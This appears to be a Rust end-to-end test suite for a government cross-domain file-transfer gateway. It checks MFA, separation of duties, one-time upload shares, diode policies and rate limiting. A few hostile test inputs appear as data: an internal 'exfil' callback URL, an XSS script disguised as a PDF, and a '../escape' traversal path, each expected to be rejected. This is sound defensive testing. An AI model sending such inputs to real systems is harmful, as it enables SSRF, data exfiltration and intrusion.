        "policy": "bidirectional-controlled",
        "profile": "default",
        "classification": "TLP:AMBER",
        "target_classification": "TLP:CLEAR",
        "retention_days": 14,
        "retention_purpose": "PM&C cross-domain review",
    }))
    .unwrap();
    let (st, _, raw_resp) = h
        .send(
            Request::builder()
                .method(Method::POST)
                .uri("/api/v4/transfer/submit")
                .header(COOKIE, &admin_cookie)
                .header(CONTENT_TYPE, "application/json")
                .header("idempotency-key", idem_key)
                .body(Body::from(body_bytes.clone()))
                .unwrap(),
        )
        .await;
    assert_eq!(
        st,
        StatusCode::OK,
        "transfer submit failed: {}",
        String::from_utf8_lossy(&raw_resp)
    );
    let sub_json: Value = serde_json::from_slice(&raw_resp).unwrap();
    assert_eq!(sub_json["api_response"]["released"], false);
    let qid = sub_json["api_response"]["transfer"]["id"]
        .as_str()
        .unwrap()
        .to_string();
    assert_eq!(
        sub_json["api_response"]["transfer"]["status"],
        "pending_review"
    );

    // 2b. Replaying exact same `Idempotency-Key` returns cached response with `X-Idempotency-Replayed: true`
    let (st, replay_hdrs, replay_raw) = h
        .send(
            Request::builder()
                .method(Method::POST)
                .uri("/api/v4/transfer/submit")
                .header(COOKIE, &admin_cookie)
                .header(CONTENT_TYPE, "application/json")
                .header("idempotency-key", idem_key)
                .body(Body::from(body_bytes))
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        replay_hdrs
            .get("x-idempotency-replayed")
            .and_then(|v| v.to_str().ok()),
        Some("true")
    );
    let replay_json: Value = serde_json::from_slice(&replay_raw).unwrap();
    assert_eq!(replay_json["api_response"]["transfer"]["id"], qid);
    assert_eq!(replay_json["api_response"]["idempotent_replay"], true);

    // 2c. Reusing same `Idempotency-Key` with DIFFERENT payload must return 409 Conflict
    let (st, _, _) = h
        .send(
            Request::builder()
                .method(Method::POST)
                .uri("/api/v4/transfer/submit")
                .header(COOKIE, &admin_cookie)
                .header(CONTENT_TYPE, "application/json")
                .header("idempotency-key", idem_key)
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "filename": "different.txt",
                        "content": "Different body",
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::CONFLICT);

    // 3. Separation of Duties: `admin` (submitter) CANNOT approve their own transfer!
    let (st, _, _) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/transfer/quarantine/{qid}/review"),
            Some(&admin_cookie),
            Some(json!({
                "action": "approve",
                "justification": "Attempting self-approval",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // Download before approval must also be forbidden
    let (st, _, _) = h
        .send(
            Request::builder()
                .method(Method::GET)
                .uri(format!("/api/v4/transfer/quarantine/{qid}/download"))
                .header(COOKIE, &bob_cookie)
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // Independent `approver` (`reviewer_bob`) CAN approve and release
    let (st, _, approved) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/transfer/quarantine/{qid}/review"),
            Some(&bob_cookie),
            Some(json!({
                "action": "approve",
                "justification": "Reviewed and approved for lower-domain release",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "reviewer approval failed: {approved}");
    assert_eq!(approved["api_response"]["status"], "approved_released");

    // Download now succeeds with hardened attachment + nosniff + sandbox CSP headers
    let (st, dl_hdrs, dl_bytes) = h
        .send(
            Request::builder()
                .method(Method::GET)
                .uri(format!("/api/v4/transfer/quarantine/{qid}/download"))
                .header(COOKIE, &bob_cookie)
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(String::from_utf8_lossy(&dl_bytes).contains("Sanitized executive briefing"));
    assert_eq!(
        dl_hdrs
            .get("x-content-type-options")
            .and_then(|v| v.to_str().ok()),
        Some("nosniff")
    );

    // 4. External Entity Upload Dropbox (Qld CSU: write_only, max_uses=1, passphrase-protected)
    let (st, _, share_resp) = h
        .json_req(
            Method::POST,
            "/api/v4/shares",
            Some(&admin_cookie),
            Some(json!({
                "entity_name": "Queensland Regulated Entity",
                "folder_label": "annual-return-2026",
                "mode": "write_only",
                "profile_name": "default",
                "expires_in_hours": 24,
                "max_uses": 1,
                "passphrase": "entity-secret-passphrase",
                "retention_days": 30,
                "retention_purpose": "Statutory reporting",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "create share failed: {share_resp}");
    let share_token = share_resp["api_response"]["token"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(!share_resp["api_response"]["share"]
        .to_string()
        .contains("token_hash"));
    assert!(!share_resp["api_response"]["share"]
        .to_string()
        .contains("passphrase_hash"));

    // Public share metadata (unauthenticated)
    let (st, _, pub_info) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/public/share/{share_token}"),
            None,
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(pub_info["api_response"]["has_passphrase"], true);
    assert_eq!(pub_info["api_response"]["remaining_uses"], 1);

    // Upload without passphrase rejected (401/403)
    let (st, _, _) = h
        .send(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v4/public/share/{share_token}/upload"))
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "filename": "report.csv",
                        "content": "col1,col2\n1,2\n",
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await;
    assert!(st == StatusCode::UNAUTHORIZED || st == StatusCode::FORBIDDEN);

    // Upload with valid passphrase succeeds and consumes the 1-time use
    let (st, _, up_bytes) = h
        .send(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v4/public/share/{share_token}/upload"))
                .header(CONTENT_TYPE, "application/json")
                .header("x-share-passphrase", "entity-secret-passphrase")
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "filename": "report.csv",
                        "content": "col1,col2\n1,2\n",
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await;
    assert_eq!(
        st,
        StatusCode::OK,
        "public upload failed: {}",
        String::from_utf8_lossy(&up_bytes)
    );

    // Second upload attempt fails (one-time access exhausted!)
    let (st, _, _) = h
        .send(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v4/public/share/{share_token}/upload"))
                .header(CONTENT_TYPE, "application/json")
                .header("x-share-passphrase", "entity-secret-passphrase")
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "filename": "second.csv",
                        "content": "a,b\n",
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await;
    assert_ne!(st, StatusCode::OK);

    // 5. Pure-Rust RFC 6238 TOTP MFA enroll -> verify -> enforced on login -> recovery code works
    let (st, _, mfa_enroll) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/mfa/enroll",
            Some(&bob_cookie),
            Some(json!({ "current_password": "reviewer-password-123" })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "mfa enroll failed: {mfa_enroll}");
    let secret = mfa_enroll["api_response"]["secret_b32"]
        .as_str()
        .unwrap()
        .to_string();
    let recovery_code = mfa_enroll["api_response"]["recovery_codes"][0]
        .as_str()
        .unwrap()
        .to_string();
    let now_unix = chrono::Utc::now().timestamp().max(0) as u64;
    let code = gantry_server::enterprise_auth::totp_code_at(&secret, now_unix).unwrap();

    let (st, _, mfa_ver) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/mfa/verify",
            Some(&bob_cookie),
            Some(json!({ "totp_code": code })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "mfa verify failed: {mfa_ver}");
    assert_eq!(mfa_ver["api_response"]["enabled"], true);

    // Login without MFA code must now be rejected
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/login",
            None,
            Some(json!({
                "user": "reviewer_bob",
                "password": "reviewer-password-123",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);

    // Login with single-use recovery code succeeds
    let (st, signed_in, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/login",
            None,
            Some(json!({
                "user": "reviewer_bob",
                "password": "reviewer-password-123",
                "recovery_code": recovery_code,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let cookie = signed_in["set-cookie"].to_str().unwrap();
    let (_, _, status) = h
        .json_req(Method::GET, "/api/v4/auth/mfa/status", Some(cookie), None)
        .await;
    assert_eq!(status["api_response"]["signed_in_with_mfa"], true);
    assert_eq!(status["api_response"]["single_sign_on"], false);

    // Reusing the same recovery code must fail (single-use burn!)
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/login",
            None,
            Some(json!({
                "user": "reviewer_bob",
                "password": "reviewer-password-123",
                "recovery_code": recovery_code,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);

    // 6. OIDC Provider config + PKCE authorize URL
    let (st, _, _) = h
        .json_req(
            Method::PUT,
            "/api/v4/auth/sso/providers/entra-gov",
            Some(&admin_cookie),
            Some(json!({
                "id": "entra-gov",
                "name": "Australian Gov Entra ID",
                "kind": "oidc",
                "enabled": true,
                "issuer_url": "https://login.microsoftonline.com/tenant/v2.0",
                "authorization_endpoint": "https://login.microsoftonline.com/tenant/oauth2/v2.0/authorize",
                "client_id": "gantry-client-id",
                "redirect_uri": "https://gantry.gov.au/api/v4/auth/oidc/entra-gov/callback",
                "scopes": ["openid", "profile", "email"],
                "group_claim": "groups",
                "role_mappings": {},
                "clearance_mappings": {},
                "updated_at": chrono::Utc::now(),
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, _, oidc_auth) = h
        .json_req(
            Method::GET,
            "/api/v4/auth/oidc/entra-gov/authorize",
            None,
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK, "oidc authorize failed: {oidc_auth}");
    assert!(oidc_auth["api_response"]["authorize_url"]
        .as_str()
        .unwrap()
        .contains("code_challenge_method=S256"));
    assert!(oidc_auth["api_response"]["authorize_url"]
        .as_str()
        .unwrap()
        .starts_with("https://login.microsoftonline.com/tenant/oauth2/v2.0/authorize?"));
}

#[tokio::test]
async fn council_security_and_contract_regressions_e2e() {
    let h = TestHarness::new(false);
    let admin_cookie = h.login_admin().await;

    // Create an independent approver (`bob_approver`)
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/bob_approver",
            Some(&admin_cookie),
            Some(json!({
                "username": "bob_approver",
                "name": "Bob Approver",
                "password": "bob-password-123",
                "classification": "TLP:RED",
                "is_admin": false,
                "is_active": true,
                "roles": ["approver", "user"],
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let bob_cookie = h.login_as("bob_approver", "bob-password-123").await;

    // 1. Council H1 + C1 + M3: MFA enroll -> verify -> re-enroll returns 409 -> login without code
    // returns 401 with { mfa_required: true } -> disable via recovery_code succeeds
    let (st, enroll_hdrs, enroll_body) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/mfa/enroll",
            Some(&bob_cookie),
            Some(json!({ "current_password": "bob-password-123" })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(enroll_hdrs
        .get("cache-control")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .contains("no-store"));
    let secret = enroll_body["api_response"]["secret_b32"]
        .as_str()
        .unwrap()
        .to_string();
    let rec_code = enroll_body["api_response"]["recovery_codes"][0]
        .as_str()
        .unwrap()
        .to_string();
    let now_unix = chrono::Utc::now().timestamp().max(0) as u64;
    let totp = gantry_server::enterprise_auth::totp_code_at(&secret, now_unix).unwrap();

    // An issued but unverified secret is reported as pending so the console can show it.
    let (st, _, pending_status) = h
        .json_req(
            Method::GET,
            "/api/v4/auth/mfa/status",
            Some(&bob_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(pending_status["api_response"]["enabled"], false);
    assert_eq!(pending_status["api_response"]["pending"], true);

    let (st, verify_hdrs, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/mfa/verify",
            Some(&bob_cookie),
            Some(json!({ "totp_code": totp })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    // X-e20c444521: MFA activation rotates the session cookie and invalidates pre-MFA sessions.
    let bob_cookie = verify_hdrs
        .get(SET_COOKIE)
        .and_then(|v| v.to_str().ok())
        .and_then(|raw| raw.split(';').next())
        .map(str::to_string)
        .expect("mfa verify must issue rotated Set-Cookie");

    // Council H1: Re-enrolling while enabled MUST fail with 409 Conflict
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/mfa/enroll",
            Some(&bob_cookie),
            Some(json!({ "current_password": "bob-password-123" })),
        )
        .await;
    assert_eq!(st, StatusCode::CONFLICT);

    // Council C1: Login with valid password and no MFA code returns 401 + mfa_required: true
    let (st, _, mfa_challenge) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/login",
            None,
            Some(json!({ "user": "bob_approver", "password": "bob-password-123" })),
        )
        .await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);
    assert_eq!(mfa_challenge["api_response"]["mfa_required"], true);

    // Council M3: Replaying the already-used TOTP code on /mfa/disable must fail
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/mfa/disable",
            Some(&bob_cookie),
            Some(json!({ "current_password": "bob-password-123", "totp_code": totp })),
        )
        .await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);

    // Council M3: Disabling with a single-use recovery_code succeeds
    let (st, _, disabled_body) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/mfa/disable",
            Some(&bob_cookie),
            Some(json!({ "current_password": "bob-password-123", "recovery_code": rec_code })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(disabled_body["api_response"]["enabled"], false);

    // 2. Council H6 + M4/M7: SSO provider PUT without `kind` defaults to "oidc"; public GET hides
    // mappings and disabled providers while Admin GET returns full config
    let (st, _, _) = h
        .json_req(
            Method::PUT,
            "/api/v4/auth/sso/providers/gov-oidc",
            Some(&admin_cookie),
            Some(json!({
                "id": "gov-oidc",
                "name": "Gov OIDC",
                "enabled": true,
                "issuer_url": "https://idp.example.gov.au/realms/main",
                "client_id": "gantry-web",
                "redirect_uri": "https://gantry.example.gov.au/api/v4/auth/oidc/gov-oidc/callback",
                "scopes": ["openid", "profile"],
                "group_claim": "groups",
                "role_mappings": { "secret-admins": ["admin"] },
                "clearance_mappings": { "secret-admins": "TLP:RED" },
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let (st, _, _) = h
        .json_req(
            Method::PUT,
            "/api/v4/auth/sso/providers/disabled-idp",
            Some(&admin_cookie),
            Some(json!({
                "id": "disabled-idp",
                "name": "Disabled IdP",
                "enabled": false,
                "issuer_url": "https://disabled.example.gov.au/realms/main",
                "client_id": "gantry-disabled",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, _, pub_sso) = h
        .json_req(Method::GET, "/api/v4/auth/sso/providers", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    let pub_items = pub_sso["api_response"]["items"].as_array().unwrap();
    assert_eq!(pub_items.len(), 1);
    assert_eq!(pub_items[0]["id"], "gov-oidc");
    assert!(pub_items[0].get("role_mappings").is_none());
    assert!(pub_items[0].get("clearance_mappings").is_none());

    let (st, _, admin_sso) = h
        .json_req(
            Method::GET,
            "/api/v4/auth/sso/providers",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        admin_sso["api_response"]["items"].as_array().unwrap().len(),
        2
    );

    // 3. Council M5: MCP `list_directional_policies` includes built-in presets on a fresh DB
    let (st, _, mcp_pol) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            Some(&admin_cookie),
            Some(json!({
                "jsonrpc": "2.0",
                "id": 99,
                "method": "tools/call",
                "params": {
                    "name": "list_directional_policies",
                    "arguments": {}
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let mcp_text = mcp_pol["result"]["content"][0]["text"].as_str().unwrap();
    assert!(mcp_text.contains("one-way-low-to-high"));
    assert!(mcp_text.contains("bidirectional-controlled"));

    // 4. Council M6: High-to-low transfer under one-way-low-to-high is held with directional_blocked;
    // non-admin approver CANNOT approve it; admin without urgent_override CANNOT approve it; admin
    // with urgent_override CAN approve it.
    let (st, _, one_way_tx) = h
        .json_req(
            Method::POST,
            "/api/v4/transfer/submit",
            Some(&bob_cookie),
            Some(json!({
                "filename": "classified.txt",
                "content": "Sensitive note",
                "policy": "one-way-low-to-high",
                "classification": "TLP:RED",
                "target_classification": "TLP:CLEAR",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(one_way_tx["api_response"]["released"], false);
    let blocked_id = one_way_tx["api_response"]["transfer"]["id"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(one_way_tx["api_response"]["transfer"]["reasons"]
        .as_array()
        .unwrap()
        .iter()
        .any(|r| r == "directional_blocked"));

    // Admin without urgent_override is rejected (403)
    let (st, _, _) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/transfer/quarantine/{blocked_id}/review"),
            Some(&admin_cookie),
            Some(json!({
                "action": "approve",
                "justification": "Normal approval attempt",
                "urgent_override": false,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // Admin WITH urgent_override is STILL blocked on unidirectional one-way-low-to-high diode (Council H3)!
    let (st, _, _) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/transfer/quarantine/{blocked_id}/review"),
            Some(&admin_cookie),
            Some(json!({
                "action": "approve",
                "justification": "Emergency override must NOT break a one-way diode",
                "urgent_override": true,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // Council C2: Unallowlisted / internal callback_url is rejected at submit time
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/transfer/submit",
            Some(&admin_cookie),
            Some(json!({
                "filename": "note.csv",
                "content": "a,b\n1,2\n",
                "policy": "one-way-low-to-high",
                "classification": "TLP:CLEAR",
                "target_classification": "TLP:AMBER",
                "callback_url": "http://127.0.0.1:9999/exfil",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // 5. Council M1: Sponsor Separation of Duties on external share upload
    let (st, _, share_res) = h
        .json_req(
            Method::POST,
            "/api/v4/shares",
            Some(&admin_cookie),
            Some(json!({
                "entity_name": "Sponsor Test Partner",
                "mode": "write_only",
                "profile_name": "zero-trust",
                "max_uses": 2,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let tok = share_res["api_response"]["token"]
        .as_str()
        .unwrap()
        .to_string();
    // Upload spoofed PDF (HTML content named .pdf -> blocked by true_type -> quarantined)
    let (st, _, up_bytes) = h
        .send(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v4/public/share/{tok}/upload"))
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "filename": "spoofed.pdf",
                        "content": "<html><script>alert(1)</script></html>",
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let up_json: Value = serde_json::from_slice(&up_bytes).unwrap();
    let ext_qid = up_json["api_response"]["quarantine_id"]
        .as_str()
        .expect("spoofed upload must be quarantined")
        .to_string();

    // Admin sponsored the share -> SoD blocks admin from approving it (403)!
    let (st, _, _) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/transfer/quarantine/{ext_qid}/review"),
            Some(&admin_cookie),
            Some(json!({
                "action": "reject",
                "justification": "Self-review by sponsor must fail",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // Independent approver `bob_approver` CAN review it
    let (st, _, _) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/transfer/quarantine/{ext_qid}/review"),
            Some(&bob_cookie),
            Some(json!({
                "action": "reject",
                "justification": "Confirmed spoofed PDF from external upload",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    // 6. Watched-folder connector E2E (traversal blocked, sweep releases clean & quarantines spoofed)
    let (st, _, _) = h
        .json_req(
            Method::PUT,
            "/api/v4/transfer/connectors/bad-path",
            Some(&admin_cookie),
            Some(json!({
                "id": "bad-path",
                "name": "Bad Traversal",
                "watch_subdir": "../escape",
                "output_subdir": "out",
                "quarantine_subdir": "quar",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);

    // Council H5: output_subdir == quarantine_subdir is rejected (400)
    let (st, _, _) = h
        .json_req(
            Method::PUT,
            "/api/v4/transfer/connectors/shared-out-quar",
            Some(&admin_cookie),
            Some(json!({
                "id": "shared-out-quar",
                "name": "Shared Output Quarantine",
                "watch_subdir": "in_a",
                "output_subdir": "same_dir",
                "quarantine_subdir": "same_dir",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);

    let (st, _, _) = h
        .json_req(
            Method::PUT,
            "/api/v4/transfer/connectors/diode-01",
            Some(&admin_cookie),
            Some(json!({
                "id": "diode-01",
                "name": "Diode Dropzone",
                "watch_subdir": "diode_in",
                "output_subdir": "diode_out",
                "quarantine_subdir": "diode_quar",
                "profile_name": "zero-trust",
                "directional_policy_name": "one-way-low-to-high",
                "classification": "TLP:CLEAR",
                "target_classification": "TLP:AMBER",
                "delete_source_after_ingest": true,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let watch_root = h._dir.path().join("transfers").join("diode_in");
    std::fs::create_dir_all(&watch_root).unwrap();
    let clean_csv = b"col1,col2\n1,2\n";
    let clean_csv_sha = hex::encode(Sha256::digest(clean_csv));
    std::fs::write(watch_root.join("clean.csv"), clean_csv).unwrap();
    std::fs::write(
        watch_root.join("spoof.pdf"),
        b"<html><script>alert(1)</script></html>",
    )
    .unwrap();

    let (st, _, sweep) = h
        .json_req(
            Method::POST,
            "/api/v4/transfer/connectors/diode-01/run",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK, "connector run failed: {sweep}");
    assert_eq!(sweep["api_response"]["processed"], 2);
    assert_eq!(sweep["api_response"]["released"], 1);
    assert_eq!(sweep["api_response"]["quarantined"], 1);
    assert!(h
        ._dir
        .path()
        .join("transfers")
        .join("diode_out")
        .join(format!("{}_clean.csv", &clean_csv_sha[..8]))
        .exists());
    assert!(!watch_root.join("clean.csv").exists());
}

#[tokio::test]
async fn e2e_mde_status_and_mde_indicators_sink_crud_and_metrics() {
    let h = TestHarness::new(false);
    let admin_cookie = h.login_admin().await;

    // 1. Inspect initial MDE 3-layer status
    let (st, _, body) = h
        .json_req(Method::GET, "/api/v4/system/mde", Some(&admin_cookie), None)
        .await;
    assert_eq!(st, StatusCode::OK, "GET /api/v4/system/mde failed: {body}");
    assert_eq!(body["api_response"]["indicator_sinks_count"], 0);

    // 2. Register an MDE Indicators closed-loop sink
    let (st, _, created) = h
        .json_req(
            Method::POST,
            "/api/v4/system/sinks",
            Some(&admin_cookie),
            Some(json!({
                "name": "AU Gov MDE Auto-Block",
                "kind": "mde_indicators",
                "tenant_id": "00000000-0000-0000-0000-000000000001",
                "client_id": "gantry-mde-client",
                "client_secret_env": "GANTRY_MDE_CLIENT_SECRET",
                "api_url": "https://au.api.security.microsoft.com",
                "action": "BlockAndRemediate",
                "expiration_days": 60,
                "min_score": 500
            })),
        )
        .await;
    assert_eq!(
        st,
        StatusCode::OK,
        "POST mde_indicators sink failed: {created}"
    );
    let sink_id = created["api_response"]["id"].as_str().unwrap().to_string();
    assert_eq!(created["api_response"]["kind"], "mde_indicators");
    assert!(created["api_response"]["target"]
        .as_str()
        .unwrap()
        .contains("au.api.security.microsoft.com"));

    // Without `min_score` it must not block files that nothing was found in.
    let (st, _, reply) = h
        .json_req(
            Method::POST,
            "/api/v4/system/sinks",
            Some(&admin_cookie),
            Some(json!({
                "id": "mde-default", "name": "MDE", "kind": "mde_indicators",
                "tenant_id": "00000000-0000-0000-0000-000000000001",
                "client_id": "gantry-mde-client", "enabled": false,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "{reply}");
    let sinks = h.state.engine.sinks().list_sinks();
    let sink = sinks.iter().find(|sink| sink.id == "mde-default").unwrap();
    assert_eq!(sink.kind.min_score(), 500);

    // 3. MDE status and Prometheus /metrics reflect active MDE indicator sink
    let (st, _, mde_after) = h
        .json_req(Method::GET, "/api/v4/system/mde", Some(&admin_cookie), None)
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mde_after["api_response"]["indicator_sinks_enabled"], 1);

    let req = Request::builder()
        .method(Method::GET)
        .uri("/metrics")
        .header(COOKIE, &admin_cookie)
        .body(Body::empty())
        .unwrap();
    let (st, _, metrics_bytes) = h.send(req).await;
    assert_eq!(st, StatusCode::OK);
    let metrics_text = String::from_utf8_lossy(&metrics_bytes);
    assert!(metrics_text.contains("gantry_mde_indicator_sinks_total 1"));
    assert!(metrics_text.contains("gantry_mde_local_configured"));
    assert!(metrics_text.contains("gantry_mde_cloud_configured"));

    // 4. Delete sink
    let (st, _, del) = h
        .json_req(
            Method::DELETE,
            &format!("/api/v4/system/sinks/{sink_id}"),
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK, "delete mde sink failed: {del}");
}

#[tokio::test]
async fn right_passwords_do_not_use_up_the_limit_for_wrong_ones() {
    let h = TestHarness::new(false);
    for _ in 0..70 {
        h.login_admin().await;
    }
    let wrong = || {
        h.json_req(
            Method::POST,
            "/api/v4/auth/login/",
            None,
            Some(json!({ "user": "admin", "password": "wrong" })),
        )
    };
    // Signing in clears what failed for the account, but not what failed from the address.
    for n in 0..60 {
        let (_, _, body) = wrong().await;
        let message = body["api_error_message"].as_str().unwrap_or_default();
        assert!(message.starts_with("Invalid username"), "{n}: {message}");
        if n % 10 == 0 {
            h.login_admin().await;
        }
    }
    let (status, _, body) = wrong().await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
    let message = body["api_error_message"].as_str().unwrap_or_default();
    assert!(message.starts_with("Too many failed"), "{message}");
}
